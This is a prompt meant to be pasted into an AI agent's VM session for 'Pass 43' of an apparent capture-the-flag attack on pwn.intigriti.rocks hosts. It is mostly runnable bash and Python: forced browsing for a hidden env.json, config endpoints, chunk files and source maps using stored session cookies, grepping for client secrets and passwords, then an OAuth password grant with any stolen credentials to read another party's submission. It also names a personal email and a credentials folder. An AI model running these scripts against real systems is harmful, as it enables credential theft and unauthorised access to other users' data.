# Pass 43 — The Env Hunt (Four Keys to the Flag)

Copy this entire prompt into the VM Claude session. Self-contained.

---

## THE SITUATION

Pass 42 found the EXACT code path to the flag in the SPA bundle:

```javascript
// SPA's loadAccessToken() does password grant:
n.set('username', this.getEnv('username'))
n.set('password', this.getEnv('password'))
n.set('client_id', this.getEnv('client_id'))
n.set('client_secret', this.getEnv('client_secret'))
// scope = "user_api core_api company_api groups_api feature_api support_api
//          configuration_api communication_api external_integrations_api
//          researcher_profile_api researcher_external_api_platform invoice_api
//          baselinescanner_api ai_agents_api"
// POSTs to /connect/token
```

This flow is gated by `iB$1()` (agent-mode flag, defined in a chunk file).
The researcher env.json has 16 keys but NOT these four credentials.
**They're in a different env.json — the agent/embedded build's config.**

**Finding that env.json = finding the flag.** All four credentials in one file.

---

## RULES

Account: ogunlanadayo01187@gmail.com (creds on disk at `/home/ubuntu/intigriti-pwn-creds/`)
Header: `X-Intigriti-Username: treyky` on every request.
Pacing: 2.5s between requests (1.5s for read-only static file probes).
Flag → `/tmp/flag.txt` ONLY. Results → `vm-results/43-env-hunt-results.md`.

---

## PHASE 1: Env File Path Enumeration (HIGHEST PRIORITY)

The agent env.json exists. It's served by the BFF/YARP somewhere.
Exhaustively probe every plausible path.

```bash
#!/bin/bash
BASE="https://app.pwn.intigriti.rocks"
HDR="X-Intigriti-Username: treyky"
COOKIE=$(cat /home/ubuntu/intigriti-pwn-creds/main.cookies)
CSRF=$(cat /home/ubuntu/intigriti-pwn-creds/main.csrf)
CH="__Host-Intigriti.Web.Researcher=$COOKIE; __Host-Intigriti.CsrfToken.Researcher=$CSRF"

check_env() {
  local URL="$1"
  local BODY=$(curl -sS -w "\n%{http_code}" \
    -H "$HDR" -H "X-CSRF-TOKEN: $CSRF" -H "Cookie: $CH" \
    "$URL" 2>&1)
  local CODE=$(echo "$BODY" | tail -1)
  local CONTENT=$(echo "$BODY" | head -c 5000)
  local LEN=${#CONTENT}
  
  # Skip catch-all HTML (>100KB) and 404s
  if [ "$LEN" -gt 100000 ] || [ "$CODE" = "404" ]; then
    return 1
  fi
  
  # Check if it's JSON with credentials
  if echo "$CONTENT" | grep -qi "client_id\|client_secret\|username.*password"; then
    echo "*** CREDENTIALS FOUND at $URL ***"
    echo "$CONTENT"
    echo "$CONTENT" > /tmp/agent_env.json
    return 0
  fi
  
  # Report any JSON response
  if echo "$CONTENT" | python3 -c "import sys,json; json.load(sys.stdin)" 2>/dev/null; then
    echo "[JSON $CODE] $URL"
    echo "$CONTENT" | head -c 500
    echo
    return 2
  fi
  
  # Report non-404 non-HTML responses
  if [ "$CODE" != "404" ] && [ "$LEN" -lt 100000 ]; then
    echo "[$CODE ${LEN}B] $URL"
  fi
  return 1
}

echo "=== PHASE 1A: Env file variants at researcher path ==="
VARIANTS=(
  "env.json" "env.agent.json" "env.embedded.json" "env.local.json"
  "env.development.json" "env.dev.json" "env.staging.json" "env.test.json"
  "env.production.json" "env.prod.json" "env.backend.json" "env.internal.json"
  "env.triage.json" "env.company.json" "env.support.json" "env.admin.json"
  "env.ai.json" "env.agents.json" "env.service.json" "env.bot.json"
  "environment.json" "config.json" "settings.json" "app.config.json"
  ".env.json" "env.override.json" "env.secrets.json"
)

for V in "${VARIANTS[@]}"; do
  check_env "$BASE/researcher/assets/config/$V"
  sleep 1.5
done

echo -e "\n=== PHASE 1B: Root and non-portal paths ==="
ROOT_PATHS=(
  "/assets/config/env.json"
  "/assets/config/env.agent.json"
  "/assets/config/env.embedded.json"
  "/config/env.json"
  "/env.json"
  "/config.json"
  "/settings.json"
  "/app.config.json"
  "/.env"
  "/.env.json"
  "/agent/assets/config/env.json"
  "/agents/assets/config/env.json"
  "/embedded/assets/config/env.json"
  "/triage/assets/config/env.json"
  "/support/assets/config/env.json"
  "/admin/assets/config/env.json"
  "/internal/assets/config/env.json"
  "/bot/assets/config/env.json"
  "/service/assets/config/env.json"
  "/ai/assets/config/env.json"
)

for P in "${ROOT_PATHS[@]}"; do
  check_env "$BASE$P"
  sleep 1.5
done

echo -e "\n=== PHASE 1C: embedded.pwn.intigriti.rocks ==="
# This subdomain was checked for WebSocket (404) but NEVER for HTTP!
EMBEDDED="https://embedded.pwn.intigriti.rocks"
EMBEDDED_PATHS=(
  "/"
  "/index.html"
  "/assets/config/env.json"
  "/researcher/assets/config/env.json"
  "/embedded/assets/config/env.json"
  "/agent/assets/config/env.json"
)

for P in "${EMBEDDED_PATHS[@]}"; do
  echo -e "\n--- $EMBEDDED$P ---"
  RESP=$(curl -sS -D- -w "\n%{http_code}" \
    -H "$HDR" "$EMBEDDED$P" 2>&1)
  CODE=$(echo "$RESP" | tail -1)
  HEADERS=$(echo "$RESP" | head -20)
  echo "Status: $CODE"
  echo "$HEADERS" | grep -i "content-type\|location\|set-cookie" | head -5
  
  BODY=$(echo "$RESP" | tail -n +2 | head -c 2000)
  if echo "$BODY" | grep -qi "client_id"; then
    echo "*** CREDENTIALS! ***"
    echo "$BODY"
  elif [ "$CODE" != "000" ] && [ "$CODE" != "404" ]; then
    echo "Body preview: ${BODY:0:300}"
  fi
  sleep 2
done

echo -e "\n=== PHASE 1D: api.pwn env/config endpoints ==="
API="https://api.pwn.intigriti.rocks"
API_PATHS=(
  "/env.json"
  "/config"
  "/config.json"
  "/.env"
  "/external/company/config"
  "/external/company/env.json"
  "/external/researcher/config"
)

for P in "${API_PATHS[@]}"; do
  check_env "$API$P"
  sleep 1.5
done
```

---

## PHASE 2: Configuration API Deep Enumeration

Pass 42 found `/api/configuration/industries` and `/api/configuration/skills`
return 200. This backend might serve environment configs or integration details.

```bash
BASE="https://app.pwn.intigriti.rocks"
HDR="X-Intigriti-Username: treyky"
COOKIE=$(cat /home/ubuntu/intigriti-pwn-creds/main.cookies)
CSRF=$(cat /home/ubuntu/intigriti-pwn-creds/main.csrf)
CH="__Host-Intigriti.Web.Researcher=$COOKIE; __Host-Intigriti.CsrfToken.Researcher=$CSRF"

echo "=== Configuration API surface ==="
CONFIG_PATHS=(
  "/api/configuration"
  "/api/configuration/"
  "/api/configuration/health"
  "/api/configuration/swagger"
  "/api/configuration/openapi.json"
  "/api/configuration/api-docs"
  "/api/configuration/env"
  "/api/configuration/environment"
  "/api/configuration/settings"
  "/api/configuration/config"
  "/api/configuration/clients"
  "/api/configuration/integrations"
  "/api/configuration/connections"
  "/api/configuration/applications"
  "/api/configuration/oauth"
  "/api/configuration/credentials"
  "/api/configuration/secrets"
  "/api/configuration/features"
  "/api/configuration/feature-flags"
  "/api/configuration/industries"
  "/api/configuration/skills"
  "/api/configuration/countries"
  "/api/configuration/languages"
  "/api/configuration/currencies"
  "/api/configuration/roles"
  "/api/configuration/scopes"
  "/api/configuration/permissions"
)

for P in "${CONFIG_PATHS[@]}"; do
  RESP=$(curl -sS -w "\n%{http_code}" \
    -H "$HDR" -H "X-CSRF-TOKEN: $CSRF" -H "Cookie: $CH" \
    -H "Accept: application/json" "$BASE$P" 2>&1)
  CODE=$(echo "$RESP" | tail -1)
  BODY=$(echo "$RESP" | head -c 2000)
  LEN=${#BODY}
  
  if [ "$LEN" -lt 100000 ] && [ "$CODE" != "404" ]; then
    echo "[$CODE] $P"
    echo "  ${BODY:0:300}"
    
    if echo "$BODY" | grep -qi "client_id\|client_secret\|password"; then
      echo "  *** CREDENTIALS REFERENCE! ***"
    fi
  fi
  sleep 2
done
```

---

## PHASE 3: Chunk File Hunt (Find iB$1 Definition)

The agent-mode flag `iB$1()` is defined in a chunk file. Finding it tells us
exactly what triggers agent mode and where the env.json comes from.

```bash
BASE="https://app.pwn.intigriti.rocks"
HDR="X-Intigriti-Username: treyky"
COOKIE=$(cat /home/ubuntu/intigriti-pwn-creds/main.cookies)
CSRF=$(cat /home/ubuntu/intigriti-pwn-creds/main.csrf)
CH="__Host-Intigriti.Web.Researcher=$COOKIE; __Host-Intigriti.CsrfToken.Researcher=$CSRF"

# Step 3A: Fetch the current HTML shell to find script references
echo "=== Current HTML shell ==="
curl -sS -H "$HDR" -H "Cookie: $CH" \
  "$BASE/researcher/" -o /tmp/shell.html
echo "Shell size: $(wc -c < /tmp/shell.html)"
cat /tmp/shell.html

# Extract all script/link references
echo -e "\n=== Script and chunk references ==="
grep -oP '(src|href)="[^"]*"' /tmp/shell.html | sort -u

# Step 3B: Search main.js for chunk import paths
echo -e "\n=== Chunk imports in main.js ==="
# Download main.js if not already present
if [ ! -f /tmp/main.js ]; then
  curl -sS -H "$HDR" -H "Cookie: $CH" "$BASE/researcher/main.js" -o /tmp/main.js
fi

# Find all chunk references (Vite/Rollup pattern: "./chunk-HASH.js")
grep -oP '(chunk-[A-Za-z0-9_-]+\.js|[A-Za-z0-9_-]+\.chunk\.js)' /tmp/main.js | sort -u

# Also try Webpack patterns
grep -oP '[0-9]+\.[a-f0-9]+\.js' /tmp/main.js | sort -u | head -20

# Find the specific import that defines iB$1
grep -oP '.{0,100}iB\$1.{0,100}' /tmp/main.js | head -10

echo -e "\n=== Step 3C: Fetch each chunk ==="
# Collect all chunk filenames
CHUNKS=$(grep -oP '(chunk-[A-Za-z0-9_-]+\.js)' /tmp/main.js | sort -u)
echo "Found chunks: $CHUNKS"

for CHUNK in $CHUNKS; do
  echo -e "\n--- Fetching $CHUNK ---"
  curl -sS -H "$HDR" -H "Cookie: $CH" \
    "$BASE/researcher/$CHUNK" -o "/tmp/$CHUNK"
  SIZE=$(wc -c < "/tmp/$CHUNK")
  echo "Size: $SIZE"
  
  # Skip if it's the catch-all HTML
  if [ "$SIZE" -gt 100000 ]; then
    echo "  (catch-all HTML, chunk hash rotated)"
    rm "/tmp/$CHUNK"
  else
    # Search for iB$1 or agent-mode related code
    if grep -q 'iB\$1\|isAgent\|isEmbedded\|agentMode\|embeddedMode' "/tmp/$CHUNK"; then
      echo "  *** CONTAINS AGENT MODE FLAG! ***"
      grep -oP '.{0,200}(iB\$1|isAgent|isEmbedded|agentMode|embeddedMode).{0,200}' "/tmp/$CHUNK" | head -5
    fi
    
    # Search for env/config loading
    if grep -q 'client_id\|client_secret\|getEnv\|envService\|loadEnvironment' "/tmp/$CHUNK"; then
      echo "  *** CONTAINS ENV LOADING CODE! ***"
      grep -oP '.{0,200}(client_id|client_secret|getEnv|loadEnvironment).{0,200}' "/tmp/$CHUNK" | head -5
    fi
  fi
  sleep 1.5
done
```

---

## PHASE 4: Vite/Build Manifest + Source Maps

Vite generates a manifest.json listing all chunks and their hashes.

```bash
BASE="https://app.pwn.intigriti.rocks"
HDR="X-Intigriti-Username: treyky"
COOKIE=$(cat /home/ubuntu/intigriti-pwn-creds/main.cookies)
CSRF=$(cat /home/ubuntu/intigriti-pwn-creds/main.csrf)
CH="__Host-Intigriti.Web.Researcher=$COOKIE; __Host-Intigriti.CsrfToken.Researcher=$CSRF"

echo "=== Build manifest ==="
MANIFEST_PATHS=(
  "/researcher/manifest.json"
  "/researcher/.vite/manifest.json"
  "/researcher/build-manifest.json"
  "/researcher/asset-manifest.json"
  "/researcher/assets/manifest.json"
  "/researcher/stats.json"
  "/researcher/webpack-stats.json"
  "/researcher/precache-manifest.json"
)

for P in "${MANIFEST_PATHS[@]}"; do
  RESP=$(curl -sS -w "\n%{http_code}" -H "$HDR" -H "Cookie: $CH" "$BASE$P" 2>&1)
  CODE=$(echo "$RESP" | tail -1)
  LEN=$(echo "$RESP" | head -c 100000 | wc -c)
  if [ "$CODE" != "404" ] && [ "$LEN" -lt 100000 ]; then
    echo "[$CODE] $P"
    echo "$RESP" | head -c 2000
    # If it's a manifest, extract all chunk filenames
    echo "$RESP" | grep -oP '"[^"]*\.js"' | sort -u
  fi
  sleep 1.5
done

echo -e "\n=== Source maps ==="
# Check all JS files for source maps
JS_FILES=("main.js" "polyfills.js" "runtime.js" "vendor.js" "scripts.js")
# Add discovered chunks
for C in $(grep -oP 'chunk-[A-Za-z0-9_-]+\.js' /tmp/main.js 2>/dev/null | sort -u); do
  JS_FILES+=("$C")
done

for JS in "${JS_FILES[@]}"; do
  for EXT in ".map" ".js.map"; do
    CODE=$(curl -sS -o /dev/null -w "%{http_code}" -H "$HDR" -H "Cookie: $CH" \
      "$BASE/researcher/${JS}${EXT}" 2>&1)
    if [ "$CODE" = "200" ]; then
      echo "*** SOURCE MAP: ${JS}${EXT} ***"
      curl -sS -H "$HDR" -H "Cookie: $CH" \
        "$BASE/researcher/${JS}${EXT}" -o "/tmp/${JS}${EXT}"
      echo "Size: $(wc -c < /tmp/${JS}${EXT})"
    fi
  done
  sleep 1
done
```

---

## PHASE 5: Use Credentials (Execute When Found)

The moment you find an env.json with client_id + client_secret + username + password:

```python
#!/usr/bin/env python3 -I
"""Password grant to get company_api token, then fetch the flag."""
import json, sys
from urllib.parse import urlencode
import urllib.request

# FILL THESE FROM THE DISCOVERED ENV.JSON:
USERNAME = "REPLACE"
PASSWORD = "REPLACE"
CLIENT_ID = "REPLACE"
CLIENT_SECRET = "REPLACE"

TOKEN_EP = "https://login.pwn.intigriti.rocks/connect/token"
SCOPE = "company_external_api offline_access core_platform:read"
# If that doesn't work, try the full scope string from the SPA:
# SCOPE = "user_api core_api company_api groups_api feature_api support_api configuration_api communication_api external_integrations_api researcher_profile_api researcher_external_api_platform invoice_api baselinescanner_api ai_agents_api"

TARGET = "FLAGPROJECT-MSH5B19R"

# Step 1: Password grant
print("Requesting token...")
data = urlencode({
    "grant_type": "password",
    "client_id": CLIENT_ID,
    "client_secret": CLIENT_SECRET,
    "username": USERNAME,
    "password": PASSWORD,
    "scope": SCOPE,
}).encode()

req = urllib.request.Request(TOKEN_EP, data=data,
    headers={"Content-Type": "application/x-www-form-urlencoded",
             "X-Intigriti-Username": "treyky"})

try:
    resp = urllib.request.urlopen(req, timeout=15)
    tokens = json.loads(resp.read())
    print(f"TOKEN: {json.dumps(tokens, indent=2)}")
    access_token = tokens["access_token"]
except urllib.error.HTTPError as e:
    body = e.read().decode()
    print(f"Token error {e.code}: {body}")
    
    # If company_external_api scope fails, try with just company_api
    if "invalid_scope" in body:
        print("Retrying with company_api scope...")
        data = urlencode({
            "grant_type": "password",
            "client_id": CLIENT_ID,
            "client_secret": CLIENT_SECRET,
            "username": USERNAME,
            "password": PASSWORD,
            "scope": "company_api core_platform:read",
        }).encode()
        req = urllib.request.Request(TOKEN_EP, data=data,
            headers={"Content-Type": "application/x-www-form-urlencoded",
                     "X-Intigriti-Username": "treyky"})
        resp = urllib.request.urlopen(req, timeout=15)
        tokens = json.loads(resp.read())
        access_token = tokens["access_token"]
    else:
        sys.exit(1)

# Step 2: Fetch the submission
print(f"\nFetching submission {TARGET}...")

# Try company external API v2.1
for path in [
    f"https://api.pwn.intigriti.rocks/external/company/v2.1/submissions/{TARGET}",
    f"https://api.pwn.intigriti.rocks/external/company/v2.0/submissions/{TARGET}",
    f"https://app.pwn.intigriti.rocks/api/core/company/submissions/{TARGET}",
    f"https://app.pwn.intigriti.rocks/api/core/submissions/{TARGET}",
]:
    print(f"\nTrying: {path}")
    try:
        req2 = urllib.request.Request(path, headers={
            "Authorization": f"Bearer {access_token}",
            "X-Intigriti-Username": "treyky",
            "Accept": "application/json"})
        resp2 = urllib.request.urlopen(req2, timeout=15)
        data = json.loads(resp2.read())
        print(f"Status: {resp2.status}")
        print(json.dumps(data, indent=2)[:5000])
        
        # Look for the flag in every field
        for key in ["pocDescription", "poc_description", "description",
                     "content", "body", "details", "flag", "text"]:
            val = data.get(key, "")
            if val:
                print(f"\n{key}: {str(val)[:200]}")
                with open("/tmp/flag.txt", "w") as f:
                    f.write(str(val))
                print("Written to /tmp/flag.txt")
                break
        break
    except urllib.error.HTTPError as e:
        print(f"  HTTP {e.code}: {e.read().decode()[:500]}")
    except Exception as e:
        print(f"  Error: {e}")
```

---

## RECORDING

Write ALL results to `vm-results/43-env-hunt-results.md`.

**Decision tree:**
- Env.json found with credentials → Phase 5 IMMEDIATELY
- Chunk file found with iB$1 definition → understand the gate, find the env
- Configuration API has /integrations or /connections → extract credentials
- embedded.pwn serves content → probe its full surface for env
- Manifest found → enumerate all chunks for the agent-mode code

**Flag → `/tmp/flag.txt` ONLY.**
